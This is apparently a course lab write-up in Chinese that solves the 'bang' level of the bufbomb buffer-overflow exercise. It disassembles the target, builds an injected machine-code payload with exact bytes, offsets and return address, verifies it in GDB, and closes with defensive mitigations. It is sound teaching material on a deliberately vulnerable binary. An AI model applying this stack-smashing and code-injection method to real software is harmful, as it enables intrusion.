# bang（扩展）：不靠参数，怎样让 bang 读到正确的全局值？

[实验五](../实验五.pdf)的 Level 2 要求进入 `bang`，而 `bang` 比较的不是自己的参数，是全局变量 `global_value` 与 cookie。前两关只要改返回地址就够了；这一关还要先执行一小段写内存的代码，再去执行 `bang`。命令都在 `labs/lab05` 目录运行。

`test` 仍在 `0x804957f` 调用 `getbuf`，它的下一条指令是 `0x8049584`；`getbuf` 的缓冲区和到返回地址的 107 字节偏移也还和上一关相同。区别在下面的 `bang`：它根本不读参数。

## bang 到底读哪个值

```sh
objdump -M att --no-show-raw-insn --disassemble=bang materials/bufbomb
```

```asm
08049453 <bang>:
 8049453: push   %ebp
 8049454: mov    %esp,%ebp
 8049456: sub    $0x8,%esp
 8049459: mov    0x804d1a8,%eax
 804945e: mov    %eax,%edx
 8049460: mov    0x804d1a0,%eax
 8049465: cmp    %eax,%edx
 8049467: jne    804948e <bang+0x3b>
 8049469: mov    0x804d1a8,%eax
 804946e: sub    $0x8,%esp
 8049471: push   %eax
 8049472: push   $0x804b0a0
 8049477: call   8049060 <printf@plt>
 ...
 8049482: push   $0x2
 8049484: call   8049dbb <validate>
 ...
 804948e: mov    0x804d1a8,%eax
 ...
 80494a9: call   8049130 <exit@plt>
```

`0x804d1a8` 是全局变量 `global_value`，`0x804d1a0` 是全局 cookie。`mov 0x804d1a8,%eax` 把 `global_value` 读进 `%eax`，`mov %eax,%edx` 又复制到 `%edx`；随后 `mov 0x804d1a0,%eax` 把 cookie 读进 `%eax`，`cmp %eax,%edx` 比较两者。相等时 `jne` 不跳，程序进入成功分支，把 `0x804d1a8` 的值作为 `%x` 参数，配上 `0x804b0a0` 处的 `"Bang!: You set global_value to 0x%x\n"` 去调用 `printf`，再用参数 2 调用 `validate`。不相等时打印 `0x804b0c5` 处的 `"Misfire: global_value = 0x%x\n"`，两条分支最后都 `exit(0)`。

整个 `bang` 的反汇编中**没有出现 `0x8(%ebp)`**，也就是没有读 `val`。所以 fizz 那套“把参数改对”的办法在这里无效，要改的是 `0x804d1a8` 这个四字节。现在进入 `bang` 之前它的初值是 0；同一进程里下一次调用还会看到上次留下的值，但重新运行 `bufbomb` 又是新进程，所以本题要在进入 `bang` 前一次性写好。

## 先让 getbuf 返回到一段自己写的代码

`getbuf` 的栈帧与上一关相同：缓冲区从 `$ebp-0x67` 开始，`0x67`（103）字节之后是保存的旧 `%ebp`，再四个字节是返回地址，所以把返回地址写到缓冲区首地址的偏移是 `0x6b = 107`。在 GDB 里读到，这次默认 userid 下 `getbuf` 的 `%ebp` 为 `0x556833c0`，所以缓冲区首地址是 `0x55683359`；这个绝对地址属于这次构建和 userid，不能当作所有环境都成立。

这一次返回地址要写成缓冲区自己的首地址 `0x55683359`（小端 `59 33 68 55`），让 `ret` 跳过去执行我们放在缓冲区开头的机器码。代码只需要做三件事：把 cookie 写进全局变量，把 `bang` 的入口压栈，然后 `ret`。

```text
c7 05 a8 d1 04 08 7e d1 64 6a     movl $0x6a64d17e,0x804d1a8
68 53 94 04 08                     push $0x08049453
c3                                 ret
```

第一条 `c7 05` 是 `movl 立即数,绝对地址`：后四个字节 `a8 d1 04 08` 是目标地址 `0x0804d1a8` 的小端写法，再后面的 `7e d1 64 6a` 是 cookie `0x6a64d17e`。执行后，全局内存里的 `global_value` 就变成 cookie 了。`push $0x08049453` 把 `bang` 的入口压到栈顶，紧接着的 `ret` 会弹出一个地址送进 `%eip`——弹出的是 `bang`，所以控制流转到 `bang` 的开始。

代码之后到偏移 106 的空位填 `0x90`（NOP），然后偏移 107–110 写返回地址 `59 33 68 55`。`getbuf` 的 `leave` 会把这 107 字节里的旧 `%ebp` 槽（偏移 103–106）弹进 `%ebp`，这里这些字节是 NOP，于是旧 `%ebp` 变成 `0x90909090`。这不碍事：`bang` 的序言 `push %ebp; mov %esp,%ebp` 会马上建立自己的帧，且它最后调用 `exit(0)`，不会再使用那个旧值。

## 原程序确认

[make_payload.py](make_payload.py) 只是在偏移 0 放上面的机器码、用 `0x90` 填到 107，再写入缓冲区首地址。推完之后可以这样运行：

```sh
make -B build/t03-bang.hex
materials/hex2raw < build/t03-bang.hex > /tmp/lab05-bang.raw
./materials/bufbomb -u 20241003223 < /tmp/lab05-bang.raw
echo "exit=$?"
```

```text
Userid: 20241003223
Cookie: 0x6a64d17e
Type string:Bang!: You set global_value to 0x6a64d17e
VALID
NICE JOB!
exit=0
```

打印出的 `global_value` 等于 cookie，并且出现 `VALID` 和 `NICE JOB!`，才说明走的是相等分支。失败分支也会 `exit(0)`，所以不能只看退出状态。

## 在 GDB 里看全局值从 0 变成 cookie

```gdb
set pagination off
break *0x8049c50
break *0x8049453
run -u 20241003223 < /tmp/lab05-bang.raw
x/wx $ebp+4
x/wx 0x804d1a8
continue
x/wx 0x804d1a8
p/x *(unsigned int*)0x804d1a0
continue
```

关键输出：

```text
Breakpoint 1, 0x08049c50 in getbuf ()
0x556833c4 <_reserved+1033156>:	0x55683359
0x804d1a8 <global_value>:	0x00000000
Breakpoint 2, 0x08049453 in bang ()
0x804d1a8 <global_value>:	0x6a64d17e
$1 = 0x6a64d17e
```

第一处停在 `Gets` 返回之后，`$ebp+4` 已经是缓冲区首地址，而 `global_value` 还是初值 0。继续执行到 `bang` 的第一条指令时，刚才那段代码已经把 `0x804d1a8` 写成了 `0x6a64d17e`，与 `0x804d1a0` 处的 cookie 相同；后面的 `cmp` 于是走相等分支。

## 为什么返回地址指向缓冲区时机器码能执行

`readelf -W -l materials/bufbomb | grep GNU_STACK` 显示 `GNU_STACK` 的权限是 `RW`，没有 `E`。但这份 `bufbomb` 的 `launcher` 还调用了 `mmap(0x55587000, 0x100000, 7, 0x132, 0, 0)`，其中 `prot = 7` 包含可读、可写和可执行，然后把栈指针切到这块区域。在 `0x8049947` 停下后，GDB 的 `info proc mappings` 能看到 `0x55587000`–`0x55687000` 为 `rwxp`。所以这里不是普通内核栈在取指令，而是这块可执行映射：`ret` 到 `0x55683359` 之后，里面的字节确实能当作机器码运行。

把这块映射的 `PROT_EXEC` 去掉能挡住本关的机器码路线，但挡不住 smoke、fizz 那种直接跳到程序已有函数的做法。更根本的修复仍是不让 `getbuf` 的写入越过缓冲区：把 `Gets` 换成有长度参数的输入函数并检查长度；栈金丝雀能在返回前发现旧 `%ebp`、返回地址被改写；PIE 和 ASLR 让写死的绝对地址不可靠。它们挡住的是不同环节，不能相互替代。

[源码](make_payload.py) · [配套说明](../details/t03-bang.md) · [上题](../t02-fizz/README.md) · [实验目录](../README.md)
